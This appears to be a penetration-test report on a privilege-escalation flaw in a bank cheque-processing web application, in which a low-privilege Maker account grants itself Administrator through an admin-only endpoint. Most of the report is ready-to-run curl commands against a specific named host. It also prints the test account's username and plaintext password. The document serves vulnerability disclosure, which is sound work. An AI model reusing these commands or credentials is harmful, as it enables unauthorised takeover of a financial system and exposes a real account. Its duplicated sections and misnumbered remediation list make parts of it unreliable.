# CAND-05 — Vertical Privilege Escalation: Maker → Admin via SaveUserRoles

## Summary
**CVSS 3.1: 9.8 (Critical)** — `AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H`
- Attack vector: Network (authenticated API)
- Attack complexity: Low
- Privileges required: Low (valid Maker session)
- User interaction: None
- Scope: Unchanged
- Confidentiality: High (full admin panel access)
- Integrity: High (can create/edit users, assign roles)
- Availability: High (can disrupt user management)

---

## Summary
A Maker account (`C57708`, userId `144`, roleId `2`) can POST to the admin-only endpoint `POST /Masters/Master/SaveUserRoles` with `userId=144&roleIds=1,2` and receive `{"success":true,"message":"SUCCESS"}`, granting itself the Administrator role (roleId `1`). After re-login, the Maker gains access to admin-only pages (`/Masters/Master/Role`, `/Masters/Master/UserMaster`) which were previously Access Denied. The change is reversible.

---

## Steps to Reproduce

**Step 1 — Login as Maker and confirm admin pages blocked:**
```bash
# Login as Maker C57708 / shubH@221133
python3 cp_login.py C57708 "shubH@221133"

# Confirm admin pages blocked
curl -k -X GET "https://ctsuat.rbl.bank.in:9443/chequeprocessing/Masters/Master/Role" \
  -b cookies_C57708.txt
# → 302 → /Account/Account/AccessDenied (228 bytes)
```

**Step 2 — Escalate to Admin:**
```bash
# Get dashboard token
curl -k -X GET "https://ctsuat.rbl.bank.in:9443/chequeprocessing/Inward/Inward/Dashboard" \
  -b cookies.txt

# Stamp Masters page
curl -k -X POST "https://ctsuat.rbl.bank.in:9443/chequeprocessing/Masters/Master/SetNavigationStamp" \
  -b cookies.txt \
  -H "RequestVerificationToken: <TOKEN>" \
  -H "X-Requested-With: XMLHttpRequest" \
  -d "menuUrl=~/Masters/Master/UserMaster"

# Escalate
curl -k -X POST "https://ctsuat.rbl.bank.in:9443/chequeprocessing/Masters/Master/SaveUserRoles" \
  -b cookies.txt \
  -H "RequestVerificationToken: <TOKEN>" \
  -H "X-Requested-With: XMLHttpRequest" \
  -d "userId=144&roleIds=1,2"
```

**Expected (vulnerable):**
```json
{"success":true,"message":"SUCCESS"}
```

**Step 3 — Re-login and verify admin access:**
```bash
# Re-login as same Maker
python3 cp_login.py C57708 "shubH@221133"

# Verify admin access
curl -k -X GET "https://ctsuat.rbl.bank.in:9443/chequeprocessing/Masters/Master/Role" \
  -b cookies.txt
# → 200 OK, "Role Management - ChequeTracking" (79,630 bytes)

curl -k -X GET "https://ctsuat.rbl.bank.in:9443/chequeprocessing/Masters/Master/UserMaster" \
  -b cookies.txt
# → 200 OK, "User Management - ChequeTracking" (93,927 bytes)
```

**Step 4 — Revert (cleanup):**
```bash
curl -k -X POST "https://ctsuat.rbl.bank.in:9443/chequeprocessing/Masters/Master/SaveUserRoles" \
  -b cookies.txt \
  -H "RequestVerificationToken: <TOKEN>" \
  -H "X-Requested-With: XMLHttpRequest" \
  -d "userId=144&roleIds=2"
# → {"success":true,"message":"SUCCESS"}

# Verify revert
curl -k -X GET "https://ctsuat.rbl.bank.in:9443/chequeprocessing/Masters/Master/Role" \
  -b cookies.txt
# → Access Denied (back to Maker only)
```

---

## Deterministic Oracle (A/A')
| State | Role | GET /Masters/Master/Role | Result |
|-------|------|--------------------------|--------|
| A (before) | Maker (role 2) | 302 → AccessDenied (228 bytes) | **Denied** |
| A' (after) | Maker+Admin (roles 1,2) | 200 OK, 79,630 bytes | **Granted** |
| Revert | Maker (role 2) | 302 → AccessDenied | **Denied** |

---

## Proof of Impact
- **Complete admin compromise** from lowest privileged role
- **Durable control** — can create/edit users, assign roles, modify menus
- **Reversible** — leaves no trace after revert
- **Least intrusive PoC** — uses Maker's own userId, reversible, no data destruction

---

## Impact
- **Complete admin compromise** from lowest privileged role
- **Durable control** — can create/edit users, assign roles, modify menus
- **Reversible** — leaves no trace after revert
- **Least intrusive PoC** — uses Maker's own userId, reversible, no data destruction

---

## Remediation
1. Add `[Authorize(Roles = "Administrator")]` to `SaveUserRoles`
2. Validate that caller cannot elevate own privileges
4. Implement audit logging for role assignment changes
5. Validate `MAKERTHRESHHOLDLIMIT` server-side on all financial actions

---

## References
- Validation record: `state/validations/CAND-05.json`
- Related: CAND-02 (read BFLA), CAND-03 (write BFLA), CAND-06 (systemic BFLA)
- Evidence: `recon/escalate_out2.txt`, `revert_out.txt`, `cp_escalate.py`, `cp_verify_access.py`